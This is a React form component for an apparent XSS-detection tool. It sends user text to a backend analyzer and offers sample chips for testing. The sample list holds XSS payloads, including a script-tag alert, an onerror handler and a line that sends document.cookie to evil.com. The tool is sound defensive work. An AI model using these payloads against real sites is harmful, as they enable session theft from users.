import { useState } from 'react';
import './InputForm.css';

export default function InputForm({ onResult, isLoading, setIsLoading }) {
  const [text, setText] = useState('');
  const [error, setError] = useState('');

  const examplePayloads = [
    { label: 'Script Tag', value: '<script>alert("XSS")</script>' },
    { label: 'Event Handler', value: '<img src=x onerror=alert(1)>' },
    { label: 'JS URI', value: '<a href="javascript:alert(document.cookie)">click</a>' },
    { label: 'DOM Manipulation', value: 'document.location="http://evil.com?c="+document.cookie' },
    { label: 'Safe Input', value: 'Hello, this is a normal message!' },
  ];

  async function handleSubmit(e) {
    e.preventDefault();
    if (!text.trim()) {
      setError('Please enter some text to analyze');
      return;
    }
    setError('');
    setIsLoading(true);
    try {
      const { analyzeInput } = await import('../api');
      const result = await analyzeInput(text);
      onResult(result);
      setText('');
    } catch (err) {
      setError(err.message || 'Analysis failed. Is the backend running?');
    } finally {
      setIsLoading(false);
    }
  }

  function handleExample(value) {
    setText(value);
    setError('');
  }

  return (
    <section className="input-form-section" id="input-section">
      <div className="section-header">
        <div className="section-icon">
          <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
            <path d="M11 4H4a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h14a2 2 0 0 0 2-2v-7" />
            <path d="M18.5 2.5a2.121 2.121 0 0 1 3 3L12 15l-4 1 1-4 9.5-9.5z" />
          </svg>
        </div>
        <div>
          <h2>Analyze Input</h2>
          <p className="section-subtitle">Enter text or select a sample payload to test</p>
        </div>
      </div>

      {/* Example payload chips */}
      <div className="example-chips">
        {examplePayloads.map((ex, i) => (
          <button
            key={i}
            type="button"
            className={`chip ${ex.label === 'Safe Input' ? 'chip-safe' : 'chip-danger'}`}
            onClick={() => handleExample(ex.value)}
          >
            <span className="chip-dot" />
            {ex.label}
          </button>
        ))}
      </div>

      <form onSubmit={handleSubmit} className="analyze-form">
        <div className="textarea-wrapper">
          <textarea
            id="xss-input"
            value={text}
            onChange={(e) => { setText(e.target.value); setError(''); }}
            placeholder="Enter potentially malicious text here..."
            rows={4}
            spellCheck={false}
          />
          <div className="char-count">{text.length} characters</div>
        </div>

        {error && (
          <div className="error-message">
            <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2">
              <circle cx="12" cy="12" r="10"/><line x1="15" y1="9" x2="9" y2="15"/><line x1="9" y1="9" x2="15" y2="15"/>
            </svg>
            {error}
          </div>
        )}

        <button
          type="submit"
          className="submit-btn"
          disabled={isLoading || !text.trim()}
          id="analyze-button"
        >
          {isLoading ? (
            <>
              <span className="spinner" />
              Analyzing...
            </>
          ) : (
            <>
              <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                <polyline points="13 17 18 12 13 7"/><polyline points="6 17 11 12 6 7"/>
              </svg>
              Analyze Input
            </>
          )}
        </button>
      </form>
    </section>
  );
}
